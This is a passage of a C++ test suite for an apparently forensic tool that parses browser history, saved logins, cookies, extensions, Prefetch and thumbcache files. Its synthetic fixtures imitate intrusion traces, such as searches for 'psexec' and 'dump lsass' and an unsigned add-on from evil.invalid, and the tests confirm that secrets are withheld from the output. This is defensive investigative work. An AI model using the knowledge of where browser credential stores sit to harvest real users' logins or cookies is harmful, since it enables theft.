		"INSERT INTO moz_places VALUES(2, 'https://tools.invalid/m.zip', NULL, '', 1, 0, 0, 0, 1700000060000000);"
		"INSERT INTO moz_historyvisits VALUES(20, 0, 1, 1700000000000000, 2, 0);"
		"INSERT INTO moz_historyvisits VALUES(21, 20, 2, 1700000060000000, 7, 0);"
		"INSERT INTO moz_anno_attributes VALUES(1, 'downloads/destinationFileURI');"
		"INSERT INTO moz_anno_attributes VALUES(2, 'downloads/metaData');"
		"INSERT INTO moz_annos VALUES(1, 2, 1, 'file:///C:/Users/wac/Downloads/m%20k.zip', 0, 4, 3, 1700000061000000, 0);"
		"INSERT INTO moz_annos VALUES(2, 2, 2, '{\"state\":1,\"deleted\":false,\"endTime\":1700000065000,\"fileSize\":4096}', 0, 4, 3, 1700000065000000, 0);"
		"INSERT INTO moz_inputhistory VALUES(1, 'psex', 1.0);",
		nullptr, nullptr, nullptr);
	sqlite3_close(writer);
	sqlite3_open_v2(encodeText((root / L"formhistory.sqlite").wstring()).c_str(), &writer, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nullptr);
	sqlite3_exec(writer,
		"CREATE TABLE moz_formhistory(id INTEGER PRIMARY KEY, fieldname TEXT, value TEXT, timesUsed INTEGER, firstUsed INTEGER, lastUsed INTEGER, guid TEXT);"
		"INSERT INTO moz_formhistory VALUES(1, 'searchbar-history', 'dump lsass', 3, 1700000000000000, 1700000300000000, 'x');",
		nullptr, nullptr, nullptr);
	sqlite3_close(writer);

	WebClientRecord base;
	base.browser = L"Firefox";
	base.browserProfile = L"abcd.default-release";
	std::vector<WebClientRecord> records;
	check(readFirefoxPlaces((root / L"places.sqlite").wstring(), base, records) == ERROR_SUCCESS && records.size() == 6,
	      "firefox: 2 places, 2 visits, 1 download, 1 typed input read");
	const WebClientRecord* visit = findRecord(records, L"Visit", L"Url", L"https://tools.invalid/m.zip");
	check(field(visit, L"Transition") == L"download" && field(visit, L"FromUrl") == L"https://search.invalid/?q=psexec"
	      && field(visit, L"VisitUtc") == timeToIso8601Utc(firefoxTime(1700000060000000LL)),
	      "firefox: the download visit, its instant, the visit it came from");
	const WebClientRecord* download = findRecord(records, L"Download", L"Url", L"https://tools.invalid/m.zip");
	check(field(download, L"TargetPath") == L"C:\\Users\\wac\\Downloads\\m k.zip" && field(download, L"State") == L"1"
	      && field(download, L"ReceivedBytes") == L"4096" && field(download, L"EndUtc") == timeToIso8601Utc(firefoxTime(1700000065000000LL))
	      && download && !download->fields.find(L"Deleted"),
	      "firefox: the download's destination, state, size, end in milliseconds");
	check(field(findRecord(records, L"TypedInput", L"Input", L"psex"), L"Url") == L"https://search.invalid/?q=psexec",
	      "firefox: what was typed in the address bar, and where it led");
	std::vector<WebClientRecord> forms;
	check(readFirefoxFormHistory((root / L"formhistory.sqlite").wstring(), base, forms) == ERROR_SUCCESS && forms.size() == 1
	      && field(&forms[0], L"FieldName") == L"searchbar-history" && field(&forms[0], L"Value") == L"dump lsass"
	      && field(&forms[0], L"TimesUsed") == L"3", "firefox: a search bar entry of the form history");
	std::filesystem::remove_all(root, ec);
}

/*! Saved logins and cookies, Chromium's and Firefox's, built here: what
 *  they say is read, their secrets — password, cookie value — never. */
void loginsAndCookies() {
	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-logins-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	std::filesystem::create_directories(root, ec);
	conf._outputDir = (root / L"output").wstring();
	auto make = [&](const wchar_t* name, const char* sql) {
		sqlite3* w = nullptr;
		sqlite3_open_v2(encodeText((root / name).wstring()).c_str(), &w, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nullptr);
		sqlite3_exec(w, sql, nullptr, nullptr, nullptr);
		sqlite3_close(w);
	};
	make(L"Login Data",
		"CREATE TABLE logins(origin_url TEXT, action_url TEXT, username_element TEXT, username_value TEXT, password_element TEXT,"
		" password_value BLOB, signon_realm TEXT, date_created INTEGER, blacklisted_by_user INTEGER, times_used INTEGER,"
		" date_last_used INTEGER, date_password_modified INTEGER);"
		"INSERT INTO logins VALUES('https://mail.invalid/', 'https://mail.invalid/login', 'u', 'alice', 'p', x'763130DEADBEEF', 'https://mail.invalid/',"
		" 13370000000000000, 0, 4, 13380000000000000, 13370000000000000);");
	make(L"Cookies",
		"CREATE TABLE cookies(creation_utc INTEGER, host_key TEXT, name TEXT, value TEXT, path TEXT, expires_utc INTEGER, is_secure INTEGER,"
		" is_httponly INTEGER, last_access_utc INTEGER, has_expires INTEGER, is_persistent INTEGER, encrypted_value BLOB);"
		"INSERT INTO cookies VALUES(13370000000000000, '.mail.invalid', 'SID', 'secret-token', '/', 13400000000000000, 1, 1, 13380000000000000, 1, 0, x'763130AA');");
	make(L"cookies.sqlite",
		"CREATE TABLE moz_cookies(id INTEGER PRIMARY KEY, name TEXT, value TEXT, host TEXT, path TEXT, expiry INTEGER, lastAccessed INTEGER,"
		" creationTime INTEGER, isSecure INTEGER, isHttpOnly INTEGER);"
		"INSERT INTO moz_cookies VALUES(1, 'sess', 'secret-token', '.forum.invalid', '/', 1800000000, 1700000300000000, 1700000000000000, 0, 1);"
		"INSERT INTO moz_cookies VALUES(2, 'sessms', 'secret-token', '.forum.invalid', '/', 1800000000000, 1700000300000000, 1700000000000000, 0, 1);");
	WebClientRecord base;
	base.browser = L"Edge";
	std::vector<WebClientRecord> records;
	check(readChromiumLogins((root / L"Login Data").wstring(), base, records) == ERROR_SUCCESS
	      && readChromiumCookies((root / L"Cookies").wstring(), base, records) == ERROR_SUCCESS && records.size() == 2,
	      "logins: Chromium's saved login and cookie read");
	const WebClientRecord* login = findRecord(records, L"SavedLogin", L"UserName", L"alice");
	check(field(login, L"Origin") == L"https://mail.invalid/" && field(login, L"Action") == L"https://mail.invalid/login"
	      && field(login, L"TimesUsed") == L"4" && field(login, L"LastUsedUtc") == timeToIso8601Utc(chromiumTime(13380000000000000LL)),
	      "logins: Chromium's login: site, account, uses, last use");
	const WebClientRecord* cookie = findRecord(records, L"Cookie", L"Name", L"SID");
	check(field(cookie, L"Host") == L".mail.invalid" && field(cookie, L"Session") == L"true" && field(cookie, L"Secure") == L"true",
	      "logins: Chromium's cookie: site, name, flags");
	records.clear();
	base.browser = L"Firefox";
	check(readFirefoxLogins(L"{\"nextId\":2,\"logins\":[{\"id\":1,\"hostname\":\"https://bank.invalid\",\"httpRealm\":null,"
	                        L"\"formSubmitURL\":\"https://bank.invalid\",\"encryptedUsername\":\"MDoEEPgAAA\",\"encryptedPassword\":\"MDoEEPgBBB\","
	                        L"\"timeCreated\":1700000000000,\"timeLastUsed\":1700000100000,\"timePasswordChanged\":1700000000000,\"timesUsed\":2}]}",
	                        base, records) == ERROR_SUCCESS
	      && readFirefoxCookies((root / L"cookies.sqlite").wstring(), base, records) == ERROR_SUCCESS && records.size() == 3,
	      "logins: Firefox's saved login and cookie read");
	const WebClientRecord* firefoxLogin = findRecord(records, L"SavedLogin", L"Origin", L"https://bank.invalid");
	check(field(firefoxLogin, L"TimesUsed") == L"2" && field(firefoxLogin, L"LastUsedUtc") == timeToIso8601Utc(firefoxTime(1700000100000000LL))
	      && firefoxLogin && !firefoxLogin->fields.find(L"Realm") && !firefoxLogin->fields.find(L"UserName"),
	      "logins: Firefox's login: site, uses, last use; its encrypted account not given");
	const WebClientRecord* firefoxCookie = findRecord(records, L"Cookie", L"Name", L"sess");
	check(field(firefoxCookie, L"ExpiresUtc") == timeToIso8601Utc(firefoxTime(1800000000000000LL)) && field(firefoxCookie, L"HttpOnly") == L"true",
	      "logins: Firefox's cookie: its expiry in seconds converted");
	const WebClientRecord* firefoxCookieMs = findRecord(records, L"Cookie", L"Name", L"sessms");
	check(field(firefoxCookieMs, L"ExpiresUtc") == timeToIso8601Utc(firefoxTime(1800000000000000LL)),
	      "logins: Firefox's cookie: its expiry in milliseconds (recent versions) converted, not dropped");
	check(readFirefoxLogins(L"not json", base, records) == HRESULT_FROM_WIN32(ERROR_INVALID_DATA), "logins: a logins.json that is no JSON refused");
	// No secret in any record: neither the passwords nor the cookie values.
	bool clean = true;
	std::vector<WebClientRecord> all;
	readChromiumLogins((root / L"Login Data").wstring(), base, all);
	readChromiumCookies((root / L"Cookies").wstring(), base, all);
	readFirefoxCookies((root / L"cookies.sqlite").wstring(), base, all);
	for (const WebClientRecord& r : all) {
		const std::wstring text = r.toJson().dump();
		if (text.find(L"secret-token") != std::wstring::npos || text.find(L"763130") != std::wstring::npos
		    || text.find(L"MDoEEPg") != std::wstring::npos) clean = false;
	}
	check(clean, "logins: no password and no cookie value in the JSON");
	std::filesystem::remove_all(root, ec);
}

/*! A Chrome profile whose History was deleted, as the collection takes it
 *  (Preferences, Login Data): the conversion used to skip any profile without
 *  a History, losing the logins and cookies that outlive a cleared history. */
void chromiumProfileWithoutHistory() {
	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-profile-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	const std::wstring mountpoint = conf.mountpoint, outputDir = conf._outputDir, jsonFolder = conf.jsonFolder;
	const std::vector<std::tuple<std::wstring, std::wstring>> profiles = conf.profiles;
	conf.mountpoint = (root / L"mount").wstring();
	conf._outputDir = (root / L"output").wstring();
	conf.jsonFolder.clear();
	conf.profiles = { { L"S-1-5-21-1-2-3-1001", L"C:\\Users\\alice" } };
	const std::filesystem::path folder = std::filesystem::path(extractedPath(L"C:\\Users\\alice\\AppData\\Local\\Google\\Chrome\\User Data")) / L"Default";
	std::filesystem::create_directories(folder, ec);
	std::ofstream(folder / L"Preferences") << "{}";
	sqlite3* w = nullptr;
	sqlite3_open_v2(encodeText((folder / L"Login Data").wstring()).c_str(), &w, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nullptr);
	sqlite3_exec(w,
		"CREATE TABLE logins(origin_url TEXT, action_url TEXT, username_element TEXT, username_value TEXT, password_element TEXT,"
		" password_value BLOB, signon_realm TEXT, date_created INTEGER, blacklisted_by_user INTEGER, times_used INTEGER,"
		" date_last_used INTEGER, date_password_modified INTEGER);"
		"INSERT INTO logins VALUES('https://mail.invalid/', '', 'u', 'alice', 'p', x'00', 'https://mail.invalid/', 13370000000000000, 0, 1, 0, 0);",
		nullptr, nullptr, nullptr);
	sqlite3_close(w);
	WebClient web;
	std::string json;
	check(web.getData() == ERROR_SUCCESS && web.toJson() == ERROR_SUCCESS
	      && readWholeFile(root / L"output" / L"web_client.json", 1 << 20, json)
	      && json.find("\"SavedLogin\"") != std::string::npos && json.find("\"alice\"") != std::string::npos
	      && json.find("\"Default\"") != std::string::npos,
	      "web client: a Chrome profile without History converted, its saved login read");
	web.clear();
	conf.mountpoint = mountpoint;
	conf._outputDir = outputDir;
	conf.jsonFolder = jsonFolder;
	conf.profiles = profiles;
	std::filesystem::remove_all(root, ec);
}

/*! The extensions (browser_extensions.h), on files laid out as Edge 157
 *  writes them (measured on the Windows 11 test VM) and as Firefox and VS
 *  Code do: an entry of Secure Preferences completed by Preferences and by
 *  its unpacked manifest, a policy extension of an older version (`state`,
 *  a bitmask of reasons), an entry only in Preferences, a path that tries
 *  to leave the Extensions folder, a folder no entry names; Firefox's
 *  add-on put there by another program; VS Code's extension installed from
 *  a file. Each field is the one written, or absent. */
void browserExtensions() {
	check(chromiumExtensionLocation(1) == L"Internal" && chromiumExtensionLocation(4) == L"Unpacked"
	      && chromiumExtensionLocation(9) == L"ExternalPolicy" && chromiumExtensionLocation(10) == L"ExternalComponent"
	      && chromiumExtensionLocation(11) == L"11" && chromiumExtensionLocation(-1) == L"-1",
	      "extensions: Chromium's locations named as ManifestLocation, another value as its number");
	auto reasons = [](const wchar_t* text) {
		Json v = Json::obj();
		std::wstring error;
		std::wstring joined;
		if (Json::parse(text, v, error)) for (const std::wstring& n : chromiumDisableReasons(v)) joined += n + L",";
		return joined;
	};
	check(reasons(L"8194") == L"PermissionsIncrease,ExternalExtension," && reasons(L"[1, 65536]") == L"UserAction,BlockedByPolicy,"
	      && reasons(L"[]") == L"" && reasons(L"0") == L"" && reasons(L"[\"x\", 1.5, {}]") == L"" && reasons(L"[536870912]") == L"536870912,",
	      "extensions: Chromium's disable reasons, a list (today) or a bitmask (before); a value of another type left out");

	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-extensions-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	const std::wstring mountpoint = conf.mountpoint, outputDir = conf._outputDir, jsonFolder = conf.jsonFolder;
	const std::vector<std::tuple<std::wstring, std::wstring>> profiles = conf.profiles;
	conf.mountpoint = (root / L"mount").wstring();
	conf._outputDir = (root / L"output").wstring();
	conf.jsonFolder.clear();
	conf.profiles = { { L"S-1-5-21-1-2-3-1001", L"C:\\Users\\alice" } };
	const std::filesystem::path profile = std::filesystem::path(extractedPath(L"C:\\Users\\alice\\AppData\\Local\\Microsoft\\Edge\\User Data")) / L"Default";
	const std::filesystem::path unpacked = profile / L"Extensions" / L"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" / L"1.0_0";
	const std::filesystem::path orphan = profile / L"Extensions" / L"dddddddddddddddddddddddddddddddd" / L"3.1_0";
	std::filesystem::create_directories(unpacked, ec);
	std::filesystem::create_directories(orphan, ec);
	std::ofstream(profile / L"Secure Preferences") <<
		"{\"extensions\":{\"settings\":{"
		"\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\":{\"location\":1,\"path\":\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\\\\1.0_0\",\"disable_reasons\":[1,8192],"
		"\"first_install_time\":\"13370000000000000\",\"last_update_time\":\"13380000000000000\","
		"\"active_permissions\":{\"api\":[\"cookies\",{\"socket\":[\"tcp-connect\"]}],\"explicit_host\":[\"<all_urls>\"],\"scriptable_host\":[\"https://bank.invalid/*\"]}},"
		"\"bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\":{\"location\":9,\"state\":1,\"disable_reasons\":8,\"path\":\"..\\\\..\\\\..\\\\Windows\","
		"\"manifest\":{\"name\":\"Policy Tool\",\"version\":\"2.0\"},\"was_installed_by_default\":false}}}}";
	std::ofstream(profile / L"Preferences") <<
		"{\"extensions\":{\"settings\":{"
		"\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\":{\"from_webstore\":false,\"location\":5},"
		"\"cccccccccccccccccccccccccccccccc\":{\"location\":4,\"path\":\"C:\\\\dev\\\\helper\",\"disable_reasons\":[],"
		"\"manifest\":{\"name\":\"__MSG_appName__\",\"version\":\"0.1\"}}}}}";
	std::ofstream(unpacked / L"manifest.json") << "{\"name\":\"Page Helper\",\"version\":\"1.0\",\"update_url\":\"https://updates.invalid/x.xml\"}";
	std::ofstream(orphan / L"manifest.json") << "{\"name\":\"Left Behind\",\"version\":\"3.1\"}";
	BrowserExtension base;
	base.application = L"Edge";
	base.browserProfile = L"Default";
	base.sid = L"S-1-5-21-1-2-3-1001";
	std::vector<BrowserExtension> records;
	check(readChromiumExtensions(profile, base, records) == ERROR_SUCCESS && records.size() == 4,
	      "extensions: three entries and a folder no entry names read");
	auto find = [&](const wchar_t* id) -> const BrowserExtension* {
		for (const BrowserExtension& r : records) if (r.fields.find(L"Id") && r.fields.find(L"Id")->text() == id) return &r;
		return nullptr;
	};
	auto text = [](const BrowserExtension* r, const wchar_t* key) {
		return r && r->fields.find(key) ? r->fields.find(key)->dump() : std::wstring();
	};
	const BrowserExtension* store = find(L"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa");
	check(store && store->fields.find(L"Name") && store->fields.find(L"Name")->text() == L"Page Helper"
	      && store->fields.find(L"Version")->text() == L"1.0" && store->fields.find(L"UpdateUrl")->text() == L"https://updates.invalid/x.xml",
	      "extensions: a store extension without a manifest in its entry: name, version and update URL from its unpacked manifest");
	check(store && store->fields.find(L"Location")->text() == L"Internal" && store->fields.find(L"FromWebStore")->text() == L"false"
	      && store->fields.find(L"Enabled")->text() == L"false" && text(store, L"DisableReasons").find(L"ExternalExtension") != std::wstring::npos
	      && store->source.find(L"Secure Preferences") != std::wstring::npos,
	      "extensions: Secure Preferences first, a member it lacks from Preferences, its reasons given and the extension disabled");
	check(store && store->fields.find(L"InstalledUtc") && store->fields.find(L"InstalledUtc")->text() == timeToIso8601Utc(chromiumTime(13370000000000000LL))
	      && store->fields.find(L"UpdatedUtc")->text() == timeToIso8601Utc(chromiumTime(13380000000000000LL)),
	      "extensions: install and update instants, microseconds since 1601 written as a string");
	check(store && text(store, L"Permissions").find(L"\"socket\"") != std::wstring::npos && text(store, L"Permissions").find(L"\"cookies\"") != std::wstring::npos
	      && text(store, L"HostPermissions").find(L"<all_urls>") != std::wstring::npos
	      && text(store, L"HostPermissions").find(L"bank.invalid") != std::wstring::npos
	      && store->fields.find(L"Path")->text().find(L"\\Extensions\\aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\\1.0_0") != std::wstring::npos,
	      "extensions: its active permissions, APIs and hosts, and its folder under Extensions");
	const BrowserExtension* policy = find(L"bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb");
	check(policy && policy->fields.find(L"Location")->text() == L"ExternalPolicy" && policy->fields.find(L"Enabled")->text() == L"true"
	      && text(policy, L"DisableReasons").find(L"UnsupportedRequirement") != std::wstring::npos && !policy->fields.find(L"Path")
	      && policy->fields.find(L"InstalledByDefault")->text() == L"false",
	      "extensions: an older entry: its state decides, its bitmask named, a path leaving Extensions not given");
	const BrowserExtension* local = find(L"cccccccccccccccccccccccccccccccc");
	check(local && local->fields.find(L"Location")->text() == L"Unpacked" && local->fields.find(L"Path")->text() == L"C:\\dev\\helper"
	      && local->fields.find(L"Name")->text() == L"__MSG_appName__" && local->fields.find(L"Enabled")->text() == L"true"
	      && !local->fields.find(L"DisableReasons") && local->source.find(L"Secure") == std::wstring::npos,
	      "extensions: an unpacked folder named only in Preferences: its absolute path, its name as written, its own source");
	const BrowserExtension* left = find(L"dddddddddddddddddddddddddddddddd");
	check(left && left->fields.find(L"UnregisteredFolder") && left->fields.find(L"Name")->text() == L"Left Behind"
	      && !left->fields.find(L"Enabled") && !left->fields.find(L"Location"),
	      "extensions: a folder of Extensions no entry names given, nothing said of what it does not tell");
	const std::wstring json = store ? store->toJson().dump() : L"";
	check(json.find(L"\"Kind\": \"Installation\"") != std::wstring::npos && json.find(L"\"Software\": \"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\"") != std::wstring::npos
	      && json.find(L"\"Application\": \"Edge\"") != std::wstring::npos,
	      "extensions: the Context: an installation of the extension's id");

	records.clear();
	base.application = L"Firefox";
	base.browserProfile = L"x1y2.default-release";
	check(readFirefoxExtensions(L"{\"schemaVersion\":36,\"addons\":[{\"id\":\"helper@evil.invalid\",\"type\":\"extension\",\"version\":\"1.2\","
	                            L"\"active\":true,\"userDisabled\":false,\"foreignInstall\":true,\"location\":\"app-profile\","
	                            L"\"path\":\"C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Mozilla\\\\Firefox\\\\Profiles\\\\x1y2.default-release\\\\extensions\\\\helper@evil.invalid.xpi\","
	                            L"\"sourceURI\":null,\"signedState\":0,\"installDate\":1700000000000,\"updateDate\":1700000100000,"
	                            L"\"defaultLocale\":{\"name\":\"Helper\"},\"userPermissions\":{\"permissions\":[\"tabs\",\"cookies\"],\"origins\":[\"<all_urls>\"]}},"
	                            L"\"not an add-on\"]}", base, records) == ERROR_SUCCESS && records.size() == 1,
	      "extensions: Firefox's add-on read, an element of another type left out");
	const BrowserExtension* addon = records.empty() ? nullptr : &records.front();
	check(addon && addon->fields.find(L"Name")->text() == L"Helper" && addon->fields.find(L"ForeignInstall")->text() == L"true"
	      && addon->fields.find(L"Enabled")->text() == L"true" && addon->fields.find(L"SignedState")->text() == L"0"
	      && !addon->fields.find(L"SourceUri") && addon->fields.find(L"InstalledUtc")->text() == timeToIso8601Utc(firefoxTime(1700000000000LL, FIREFOX_MILLISECONDS))
	      && text(addon, L"HostPermissions").find(L"<all_urls>") != std::wstring::npos,
	      "extensions: Firefox: put there by another program, unsigned, its granted hosts; a null source not written");
	check(readFirefoxExtensions(L"{\"addons\":{}}", base, records) == HRESULT_FROM_WIN32(ERROR_INVALID_DATA)
	      && readFirefoxExtensions(L"not json", base, records) == HRESULT_FROM_WIN32(ERROR_INVALID_DATA),
	      "extensions: a Firefox extensions.json that is not that JSON refused");

	records.clear();
	base.application = L"VS Code";
	base.browserProfile.clear();
	base.source = L"C:\\Users\\alice\\.vscode\\extensions\\extensions.json";
	check(readIdeExtensions(L"[{\"identifier\":{\"id\":\"pub.helper\",\"uuid\":\"0\"},\"version\":\"0.1.0\","
	                        L"\"location\":{\"$mid\":1,\"path\":\"/c:/Users/alice/.vscode/extensions/pub.helper-0.1.0\",\"scheme\":\"file\"},"
	                        L"\"relativeLocation\":\"pub.helper-0.1.0\",\"metadata\":{\"installedTimestamp\":1700000000000,\"source\":\"vsix\"}},"
	                        L"{\"identifier\":{\"id\":\"pub.other\"},\"version\":\"2.0.0\",\"relativeLocation\":\"..\\\\..\\\\Windows\"}]",
	                        base, records) == ERROR_SUCCESS && records.size() == 2,
	      "extensions: VS Code's list read");
	check(records.size() == 2 && records[0].fields.find(L"Path")->text() == L"c:\\Users\\alice\\.vscode\\extensions\\pub.helper-0.1.0"
	      && records[0].fields.find(L"InstallSource")->text() == L"vsix" && records[0].fields.find(L"InstalledUtc")
	      && !records[1].fields.find(L"Path") && records[1].fields.find(L"Version")->text() == L"2.0.0",
	      "extensions: VS Code: its folder from the URI, installed from a file; a relative folder leaving the list not given");

	// The whole artefact, from the working copy.
	const std::filesystem::path vscode = std::filesystem::path(extractedPath(L"C:\\Users\\alice\\.vscode\\extensions"));
	std::filesystem::create_directories(vscode, ec);
	std::ofstream(vscode / L"extensions.json") << "[{\"identifier\":{\"id\":\"pub.helper\"},\"version\":\"0.1.0\"}]";
	BrowserExtensions artefact;
	std::string written;
	check(artefact.getData() == ERROR_SUCCESS && artefact.toJson() == ERROR_SUCCESS
	      && readWholeFile(root / L"output" / L"browser_extensions.json", 1 << 20, written)
	      && written.find("\"Page Helper\"") != std::string::npos && written.find("\"pub.helper\"") != std::string::npos
	      && written.find("\"VS Code\"") != std::string::npos && written.find("\"BrowserProfile\": \"Default\"") != std::string::npos,
	      "extensions: browser_extensions.json written from the working copy, browser and editor");
	artefact.clear();
	conf.mountpoint = mountpoint;
	conf._outputDir = outputDir;
	conf.jsonFolder = jsonFolder;
	conf.profiles = profiles;
	std::filesystem::remove_all(root, ec);
}

/*! A Prefetch metric entry's $MFT reference: eight bytes, 48 of entry and 16
 *  of sequence, followed by the next entry. The split by hand read the
 *  sequence on four bytes — taking two from what follows — and lost the
 *  entry's high 16 bits; both are given values that show it. */
void prefetchReference() {
	const uint8_t bytes[10] = { 0x44, 0x19, 0x00, 0x00, 0x01, 0x00,   // entry 0x1_0000_1944
	                            0x02, 0x00,                           // sequence 2
	                            0xEF, 0x2D };                         // the next entry's first bytes
	const MFTInformation reference(const_cast<LPBYTE>(bytes));
	check(reference.entryIndex == 0x100001944ULL, "prefetch: $MFT reference entry on 48 bits");
	check(reference.sequenceNumber == 2, "prefetch: sequence on 16 bits, nothing read beyond the 8 bytes");
	const NtfsReference split = splitNtfsReference(0xFFFF800000000005ULL);
	check(split.entry == 0x800000000005ULL && split.sequence == 0xFFFF, "ntfs reference: high bits to the sequence only");
}

/*! Explorer's caches (CMMM). The reference is Windows itself: the 48 bytes of
 *  an entry header of the test VM's iconcache_48.db and the checksum Windows
 *  wrote after them. Then a cache built here: decoded, its checksums found
 *  valid, a byte the data checksum samples caught when changed, one it skips
 *  not — the format's own choice —, and forged lengths stopping the reading. */
void thumbcache() {
	const uint8_t header[48] = { 0x43, 0x4D, 0x4D, 0x4D, 0xF0, 0x24, 0x00, 0x00, 0xB2, 0xB4, 0x6B, 0xFD, 0xC4, 0x35, 0x14, 0x59,
	                             0x20, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00, 0x96, 0x24, 0x00, 0x00, 0x30, 0x00, 0x00, 0x00,
	                             0x30, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xBC, 0x4F, 0x4E, 0x58, 0xC0, 0x36, 0x67, 0xE7 };
	check(thumbcacheCrc64(header, sizeof header, ~0ULL) == 0x209DE6BD12D112A4ULL, "thumbcache: header checksum as Windows wrote it");
	// A cache of one entry: identifier "0123456789abcdef", 2 bytes of padding, a 2,000-byte PNG.
	const std::wstring identifier = L"0123456789abcdef";
	std::vector<uint8_t> data(2000);
	for (size_t i = 0; i < data.size(); ++i) data[i] = (uint8_t)(i * 7 + 3);
	const uint8_t png[4] = { 0x89, 'P', 'N', 'G' };
	memcpy(data.data(), png, 4);
	auto build = [&](const std::vector<uint8_t>& image, uint32_t identifierBytes) {
		std::vector<uint8_t> f(24 + 56 + identifier.size() * 2 + 2 + image.size());
		memcpy(f.data(), "CMMM", 4);
		writeLittleEndian<uint32_t>(f.data() + 4, 0x20);
		writeLittleEndian<uint32_t>(f.data() + 8, 4);                   // 256 pixels
		writeLittleEndian<uint32_t>(f.data() + 16, 24);
		writeLittleEndian<uint32_t>(f.data() + 20, (uint32_t)f.size());
		uint8_t* e = f.data() + 24;
		memcpy(e, "CMMM", 4);
		writeLittleEndian<uint32_t>(e + 4, (uint32_t)(f.size() - 24));
		writeLittleEndian<uint64_t>(e + 8, 0x0123456789ABCDEFULL);
		writeLittleEndian<uint32_t>(e + 16, identifierBytes);
		writeLittleEndian<uint32_t>(e + 20, 2);
		writeLittleEndian<uint32_t>(e + 24, (uint32_t)image.size());
		writeLittleEndian<uint32_t>(e + 28, 256);
		writeLittleEndian<uint32_t>(e + 32, 192);
		for (size_t i = 0; i < identifier.size(); ++i) writeLittleEndian<uint16_t>(e + 56 + 2 * i, (uint16_t)identifier[i]);
		memcpy(e + 56 + identifier.size() * 2 + 2, data.data(), image.size());
		writeLittleEndian<uint64_t>(e + 40, thumbcacheDataChecksum(data.data(), data.size()));
		writeLittleEndian<uint64_t>(e + 48, thumbcacheCrc64(e, 48, ~0ULL));
		return f;
	};
	std::vector<uint8_t> file = build(data, (uint32_t)identifier.size() * 2);
	ThumbcacheFile cache;
	check(decodeThumbcache(file, cache) && cache.entries.size() == 1 && cache.entries[0].hash == 0x0123456789ABCDEFULL
	      && cache.entries[0].identifier == identifier && cache.entries[0].width == 256 && cache.entries[0].height == 192
	      && cache.entries[0].dataSize == 2000 && cache.entries[0].headerChecksumValid && cache.entries[0].dataChecksumValid
	      && thumbcacheSize(cache.version, cache.type) == L"256", "thumbcache: an entry decoded, both checksums valid");
	const size_t at = cache.entries.empty() ? 0 : cache.entries[0].dataOffset;
	std::vector<uint8_t> sampled = file, skipped = file;
	sampled[at + 1024] ^= 0xFF;   // the first of the four bytes taken every 400
	skipped[at + 1030] ^= 0xFF;   // between two samples
	ThumbcacheFile a, b;
	check(decodeThumbcache(sampled, a) && a.entries.size() == 1 && !a.entries[0].dataChecksumValid,
	      "thumbcache: a byte the data checksum covers, changed, is caught");
	check(decodeThumbcache(skipped, b) && b.entries.size() == 1 && b.entries[0].dataChecksumValid,
	      "thumbcache: a byte between the samples is not — as Windows computes it");
	std::vector<uint8_t> forged = build(data, 0x7FFFFFFE);   // identifier longer than the entry
	ThumbcacheFile c;
	check(decodeThumbcache(forged, c) && c.entries.empty(), "thumbcache: a forged length stops the reading");
	std::vector<uint8_t> cut(file.begin(), file.begin() + 100);
	writeLittleEndian<uint32_t>(cut.data() + 20, 0xFFFFFFFF);   // first free place beyond the file
	ThumbcacheFile d;
	check(decodeThumbcache(cut, d) && d.entries.empty(), "thumbcache: a cut file read no further than its end");
	/* REMNANTS: an entry past the first free place, whole, is read and
	   flagged; one whose header was rewritten is not, and the walk stops
	   there; one whose image was rewritten keeps its header, not its image. */
	std::vector<uint8_t> withRemnant = file;
	withRemnant.insert(withRemnant.end(), file.begin() + 24, file.end());   // the same entry again, past the free place
	ThumbcacheFile r;
	check(decodeThumbcache(withRemnant, r) && r.entries.size() == 2 && !r.entries[0].remnant && r.entries[1].remnant
	      && r.entries[1].headerChecksumValid && r.entries[1].dataChecksumValid && r.entries[1].offset == file.size(),
	      "thumbcache: a whole entry past the first free place read as a remnant");
	std::vector<uint8_t> rewrittenHeader = withRemnant;
	rewrittenHeader[file.size() + 8] ^= 0xFF;   // its hash, which its header checksum covers
	check(decodeThumbcache(rewrittenHeader, r) && r.entries.size() == 1, "thumbcache: a remnant whose header was rewritten kept");
	std::vector<uint8_t> rewrittenImage = withRemnant;
	rewrittenImage[file.size() + (cache.entries.empty() ? 0 : cache.entries[0].dataOffset - 24)] ^= 0xFF;   // the remnant's first image byte
	check(decodeThumbcache(rewrittenImage, r) && r.entries.size() == 2 && r.entries[1].remnant && !r.entries[1].dataChecksumValid,
	      "thumbcache: a remnant whose image was rewritten lost, or its image taken as valid");
	/* VISTA (0x14): the first entry header of the Vista VM's thumbcache_96.db
	   and the checksum Windows wrote after its first 48 bytes; then a Vista
	   cache built here, the source's extension after the hash and every later
	   field eight bytes further than on Windows 7. */
	const uint8_t vistaHeader[56] = {
	                                 0x43, 0x4D, 0x4D, 0x4D, 0x90, 0x6C, 0x00, 0x00, 0x7E, 0x5A, 0x2D, 0x8B, 0xB0, 0x2B, 0x25, 0x36,
	                                 0x6A, 0x00, 0x70, 0x00, 0x67, 0x00, 0x00, 0x00, 0x20, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00,
	                                 0x36, 0x6C, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x89, 0xD6, 0x65, 0x0C, 0xFF, 0xF4, 0xE5, 0x5A,
